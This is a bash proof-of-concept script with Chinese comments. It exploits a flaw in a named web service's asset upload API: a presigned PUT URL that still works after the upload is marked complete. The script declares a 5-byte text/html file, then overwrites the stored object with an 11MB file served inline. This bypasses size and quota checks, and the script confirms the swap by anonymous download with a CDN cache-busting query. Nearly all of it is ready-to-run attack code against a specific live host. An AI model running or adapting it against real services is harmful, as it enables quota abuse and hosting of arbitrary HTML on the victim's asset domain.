#!/usr/bin/env bash
# 预签名 PUT 在 complete 后仍可复用 → 原地覆盖 object_key，绕过 file_size 声明与配额
# usage: ./presigned_reuse_overwrite.sh <JWT> [BIGFILE]
# 依赖: curl jq coreutils
set -euo pipefail

BASE=${BASE:-https://maolong.da-ai.cc}          # API 主站
ASSET=${ASSET:-https://daai-asset.da-ai.vip}    # 公开资产域（按目标替换）
JWT=${1:?usage: $0 <JWT> [BIGFILE]}
BIG=${2:-big11m.bin}
C="curl -sS --noproxy *"
AUTH="Authorization: Bearer $JWT"

# 0) 造两个文件：5 字节声明体 + 11MB 实际体
[ -f five.txt ] || printf 'AAAAA' > five.txt
[ -f "$BIG" ]   || head -c 11534336 /dev/urandom > "$BIG"
HASH5=$(sha256sum five.txt | cut -d' ' -f1)

echo "== 1) 申请预签名 URL（声明 file_size=5, text/html, image 类型）"
POL=$($C -H "$AUTH" -H 'Content-Type: application/json' -X POST "$BASE/api/v1/assets/upload-policy" \
  -d "{\"file_name\":\"e5.html\",\"mime_type\":\"text/html\",\"file_size\":5,\"asset_type\":\"image\",\"purpose\":\"batch_input\",\"content_hash\":\"$HASH5\"}")
echo "$POL" | tee pol.json
AID=$(echo "$POL" | jq -r '.asset_id')
KEY=$(echo "$POL" | jq -r '.object_key')
URL=$(echo "$POL" | jq -r '.upload_url')
[ "$AID" != "null" ] && [ "$URL" != "null" ] || { echo "policy failed"; exit 1; }

echo "== 2) 按声明大小首次上传（5B）"
$C -X PUT --data-binary @five.txt -D put1.hdr -H 'Content-Type: text/html' "$URL" >/dev/null
grep -qi '^HTTP/[0-9.]* 200' put1.hdr || { echo "PUT1 failed"; cat put1.hdr; exit 1; }
ET1=$(grep -i '^etag:' put1.hdr | tr -d '\r' | cut -d' ' -f2-)
echo "ETag1=$ET1"

echo "== 3) complete 登记"
$C -H "$AUTH" -H 'Content-Type: application/json' -X POST "$BASE/api/v1/assets/complete" \
  -d "{\"asset_id\":\"$AID\",\"file_name\":\"e5.html\",\"etag\":$ET1}" | tee complete.json
echo
echo "-- 资产详情（应看到 file_size:5）"
$C -H "$AUTH" "$BASE/api/v1/assets/$AID" | jq '{id,file_size,mime_type,upload_status}' || true

echo "== 4) 对同一个 upload_url 再 PUT 大文件（证明 complete 后 URL 未作废）"
$C -X PUT --data-binary "@$BIG" -D put2.hdr \
  -H 'Content-Type: text/html' -H 'Content-Disposition: inline' "$URL" >/dev/null
grep -qi '^HTTP/[0-9.]* 200' put2.hdr || { echo "PUT2 failed（URL 是否已过 900s？）"; cat put2.hdr; exit 1; }
ET2=$(grep -i '^etag:' put2.hdr | tr -d '\r' | cut -d' ' -f2-)
echo "ETag2=$ET2  (与 ETag1 不同 = 内容已被覆盖)"

# 再 PUT 一次，验证可反复写
$C -o /dev/null -w 'third PUT -> %{http_code}\n' -X PUT --data-binary "@few_again.tmp" -H 'Content-Type: text/html' "$URL" 2>/dev/null || true

echo "== 5) 匿名回读 + 破缓存（加 ?q2 绕 CDN）"
PUB="$ASSET/$KEY"
$C -D anon.hdr -o anon.bin "$PUB?q2"
grep -iE '^(HTTP/|content-type|content-length|etag|x-bdcdn-cache-status)' anon.hdr
echo -n "实际长度: "; wc -c < anon.bin
cmp -s "$BIG" anon.bin && echo "cmp: IDENTICAL（声明 5B 实际承载 $(stat -c%s "$BIG")B）" || echo "cmp: DIFFERS（若为旧内容，换 query 破缓存重试）"

echo "-- 覆盖后资产详情仍为 file_size:5（声明值未更新）"
$C -H "$AUTH" "$BASE/api/v1/assets/$AID" | jq '{id,file_size,mime_type}'